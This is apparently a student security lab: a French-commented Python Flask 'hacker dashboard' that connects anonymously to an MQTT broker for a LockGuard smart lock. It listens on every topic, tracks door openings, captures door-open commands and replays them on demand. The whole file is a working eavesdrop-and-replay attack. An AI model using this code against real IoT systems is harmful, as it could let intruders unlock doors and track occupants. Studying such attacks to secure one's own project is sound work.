"""Dashboard du HACKER : simulation de l'attaque A2 (écoute + rejeu MQTT).
À utiliser uniquement sur ton propre système LockGuard."""

import threading
from collections import deque
from datetime import datetime

import paho.mqtt.client as mqtt
from flask import Flask, jsonify, render_template

# Le hacker se connecte par le RÉSEAU, comme s'il était sur un autre ordinateur du Wi-Fi
BROKER_HOTE = "192.168.1.12"
BROKER_PORT = 1883
TOPIC_ECOUTE = "#"            # "#" = TOUS les topics : il écoute absolument tout

app = Flask(__name__)
verrou = threading.Lock()     # protège les données partagées entre MQTT et Flask

connexion = {"etat": "en_cours", "detail": "Tentative de connexion anonyme au broker..."}
messages = deque(maxlen=100)  # tout ce qui passe sur le réseau (les 100 derniers)
captures = []                 # les commandes interceptées, rejouables
renseignements = {"etat_porte": "inconnu", "esp32": "inconnu",
                  "nb_ouvertures": 0, "derniere_ouverture": "-"}


def maintenant() -> str:
    return datetime.now().strftime("%H:%M:%S")


# ---------------- Callbacks MQTT ----------------
def on_connect(client, userdata, flags, reason_code, properties):
    with verrou:
        if reason_code.is_failure:
            connexion.update(etat="refuse", detail=f"Connexion REFUSEE par le broker : {reason_code}")
            return
        connexion.update(etat="ok", detail="Connexion ANONYME acceptee : aucun identifiant demande !")
    client.subscribe(TOPIC_ECOUTE)


def on_disconnect(client, userdata, flags, reason_code, properties):
    with verrou:
        if connexion["etat"] == "ok":
            connexion.update(etat="perdu", detail=f"Deconnecte du broker : {reason_code}")


def on_message(client, userdata, msg):
    texte = msg.payload.decode(errors="replace")
    heure = maintenant()
    with verrou:
        messages.appendleft({"heure": heure, "topic": msg.topic,
                             "contenu": texte, "retenu": msg.retain})

        if msg.topic.endswith("/cmd"):
            # Toutes les commandes "ouvrir" sont IDENTIQUES : on les regroupe
            for c in captures:
                if c["topic"] == msg.topic and c["contenu"] == texte:
                    c["vu"] += 1
                    c["heure"] = heure
                    break
            else:
                captures.append({"id": len(captures), "heure": heure, "topic": msg.topic,
                                 "contenu": texte, "vu": 1})

        elif msg.topic.endswith("/etat"):
            renseignements["etat_porte"] = texte
            if texte == "ouverture":
                renseignements["nb_ouvertures"] += 1
                renseignements["derniere_ouverture"] = heure

        elif msg.topic.endswith("/status"):
            renseignements["esp32"] = texte


client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="hacker-laptop")
client.on_connect = on_connect
client.on_disconnect = on_disconnect
client.on_message = on_message
client.connect_async(BROKER_HOTE, BROKER_PORT)   # AUCUN identifiant, AUCUN mot de passe
client.loop_start()


# ---------------- Routes ----------------
@app.route("/")
def index():
    return render_template("hacker.html", broker=f"{BROKER_HOTE}:{BROKER_PORT}")


@app.route("/api/donnees")
def api_donnees():
    with verrou:
        return jsonify(connexion=connexion, messages=list(messages),
                       captures=captures, renseignements=renseignements)


@app.post("/api/rejouer/<int:capture_id>")
def rejouer(capture_id: int):
    with verrou:
        if capture_id >= len(captures):
            return jsonify(ok=False, detail="Capture inconnue"), 404
        capture = dict(captures[capture_id])

    if not client.is_connected():
        return jsonify(ok=False, detail="Rejeu impossible : le hacker n'est pas connecte au broker")

    # Le message est renvoyé EXACTEMENT tel qu'il a été capturé, octet pour octet
    client.publish(capture["topic"], capture["contenu"], qos=1)
    return jsonify(ok=True, detail=f"[{maintenant()}] Rejoue sur {capture['topic']} : {capture['contenu']}")


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5001, debug=True, use_reloader=False)